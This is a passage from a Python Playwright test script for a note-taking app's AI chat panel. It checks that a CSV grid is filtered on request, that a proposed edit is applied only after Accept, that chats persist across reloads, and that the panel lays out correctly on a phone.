    # -- a spreadsheet: rows shown in its grid, and a change proposed and accepted
    p.evaluate("__hatch.ai.newChat()")
    orders = 'City,Name,Amount\nAustin,Bo,5\nDenver,Ada,7\nAustin,Cy,12\n'
    p.evaluate("async (t) => { await __hatch.state.vault.writeNew(new Map([['Orders.csv', new TextEncoder().encode(t)]])) }", orders)
    send(p, 'Show me the Austin rows')
    p.wait_for_selector('.h-csv-row')
    wait_true(p, "document.querySelector('.h-csv-count')?.textContent === '2 of 3 rows'", 8)
    check('show_sheet opens the grid with the rows asked for', p.locator('.h-csv-bar').get_by_role('button', name='Remove filter: City is Austin').count() == 1 and p.locator('.h-csv-head [aria-sort=descending]').inner_text().strip() == 'Amount')
    rows_shown = p.evaluate("[...document.querySelectorAll('.h-csv-row:not([hidden])')].sort((a, b) => a.getBoundingClientRect().top - b.getBoundingClientRect().top).map(r => r.textContent)")
    check('in the order asked for', rows_shown[:2] == ['3AustinCy12', '1AustinBo5'], rows_shown)
    send(p, 'Fix the sheet')
    card = p.locator('.h-chat-edit').last
    card.locator('.h-diff').wait_for()
    check('nothing is written to the sheet before Accept', read(p, 'Orders.csv') == orders)
    card.get_by_role('button', name='Accept').click()
    wait_true(p, "__hatch.state.vault.read('Orders.csv').then(t => t.includes('Ada,99'))", 10)
    check('Accept changes only that cell', read(p, 'Orders.csv') == orders.replace('Ada,7', 'Ada,99'), read(p, 'Orders.csv'))
    wait_true(p, "[...document.querySelectorAll('.h-csv-row:not([hidden])')].some(r => r.textContent.includes('Ada99'))", 8)
    check('the open grid shows the change', True)
    if SHOTS: p.screenshot(path=f'{SHOTS}/66-chat-sheet.png')
    p.evaluate("__hatch.open('Welcome.md')"); p.wait_for_selector('.h-editor h1')

    # -- kept on this device, not in the vault
    # The conversation with the changes in it, from before the new chats above
    title = edits_title
    p.reload(); p.wait_for_selector('.h-editor h1')
    p.evaluate("__hatch.ai.show()"); p.wait_for_selector('.h-chat')
    p.get_by_role('button', name='Earlier chats').click()
    p.wait_for_selector('.h-menu [role=menuitem]')
    check('earlier chats are listed after a reload', title in p.locator('.h-menu[role=menu]').last.inner_text(), p.locator('.h-menu[role=menu]').last.inner_text())
    # A reload already came back to the chat open before it (see below), so wait for this one by its title
    p.get_by_role('menuitem').filter(has_text=title).first.click()
    wait_true(p, f"__hatch.ai.loaded.state.title === {json.dumps(title)} && __hatch.ai.loaded.state.items.length > 3", 5)
    wait_true(p, "document.querySelectorAll('.h-chat-edit').length >= 3", 5)
    check('and open again', p.locator('.h-chat-edit').count() >= 3)
    # -- the address names the open panel and chat, so a reload comes back to them
    open_id = p.evaluate("__hatch.ai.loaded.state.id")
    check('the address names the panel and the chat', p.evaluate("new URLSearchParams(location.search).get('chat')") == open_id and p.evaluate("new URLSearchParams(location.search).get('panel')") is None, p.evaluate('location.search'))
    p.add_init_script("new MutationObserver(() => { if (document.querySelector('.h-chat-empty')) window.__sawEmpty = true }).observe(document, { subtree: true, childList: true })")
    p.reload(); p.wait_for_selector('.h-editor h1'); p.wait_for_selector('.h-chat')
    wait_true(p, f"__hatch.ai.loaded.state.id === '{open_id}' && __hatch.ai.loaded.state.items.length > 3", 5)
    wait_true(p, "document.querySelectorAll('.h-chat-edit').length >= 3", 5)
    check('a reload comes back to the same chat', p.locator('.h-chat-edit').count() >= 3)
    check('without showing the empty start first', p.evaluate("window.__sawEmpty === true") is False)
    p.evaluate("__hatch.ai.newChat()"); p.wait_for_timeout(100)
    check('a new chat is not named until it has something in it', p.evaluate("new URLSearchParams(location.search).get('panel')") == 'chat' and p.evaluate("new URLSearchParams(location.search).get('chat')") is None, p.evaluate('location.search'))
    p.evaluate("__hatch.togglePanel('ai:chat')"); p.wait_for_timeout(100)
    check('a closed panel leaves the address', p.evaluate("['panel', 'chat'].every((k) => !new URLSearchParams(location.search).has(k))"), p.evaluate('location.search'))
    check('conversations are not in the vault', p.evaluate("(async () => (await __hatch.state.vault.fs.list()).some((e) => /chat/i.test(e.path)))()") is False)
    check('no page errors', not errors, errors)

    # -- phone: a full screen sheet
    phone = b.new_context(viewport={'width': 390, 'height': 844}, is_mobile=True, has_touch=True, device_scale_factor=2)
    fake2 = serve(phone)
    q = phone.new_page()
    errors2 = []
    q.on('pageerror', lambda e: errors2.append(str(e)))
    q.goto(URL); q.wait_for_selector('.h-editor h1')
    q.evaluate("(k) => __hatch.ai.config.setKey('anthropic', k)", KEY)
    q.evaluate("__hatch.ai.show()"); q.wait_for_selector('.h-chat'); q.wait_for_timeout(400)
    # Measure where the sheet ends up, not part way through sliding in
    try: q.wait_for_function("document.querySelector('.h-rightpanel').getAnimations().every((a) => a.playState === 'finished')", timeout=5000)
    except Exception: pass
    box = q.locator('.h-rightpanel').bounding_box()
    check('on a phone the chat takes the whole screen', box['x'] == 0 and box['y'] == 0 and round(box['width']) == 390 and round(box['height']) == 844, box)
    check('the field is 16px so the page does not zoom', q.evaluate("parseFloat(getComputedStyle(document.querySelector('.h-chat-input')).fontSize)") >= 16)
    q.fill('.h-chat-input', 'Add a line under the title')
    q.get_by_role('button', name='Send', exact=True).tap()
    wait_true(q, "!__hatch.ai.loaded.state.busy", 15)
    card = q.locator('.h-chat-edit').last
    card.locator('.h-diff').wait_for()
    check('nothing sticks out of the screen', q.evaluate("document.documentElement.scrollWidth <= 390 && [...document.querySelectorAll('.h-chat *')].every((e) => e.getBoundingClientRect().right <= 391)"))
    sizes = q.evaluate("[...document.querySelectorAll('.h-chat-actions .h-btn')].map((e) => e.getBoundingClientRect().height)")
    check('Accept and Reject are big enough to press', all(h >= 44 for h in sizes), sizes)
    if SHOTS: q.screenshot(path=f'{SHOTS}/65-chat-phone.png')
    card.get_by_role('button', name='Accept').tap()
    wait_true(q, "__hatch.state.vault.read('Welcome.md').then(t => t.includes('Added by the assistant.'))", 10)
    check('accepting works on a phone', True)
    q.get_by_role('button', name='Close panel').tap(); q.wait_for_timeout(300)
    check('closing the sheet goes back to the note', q.locator('.h-chat').count() == 0)
    check('no page errors on the phone', not errors2, errors2)
    b.close()
print(f'\n{len(failures)} failed' if failures else '\nall passed')
sys.exit(1 if failures else 0)
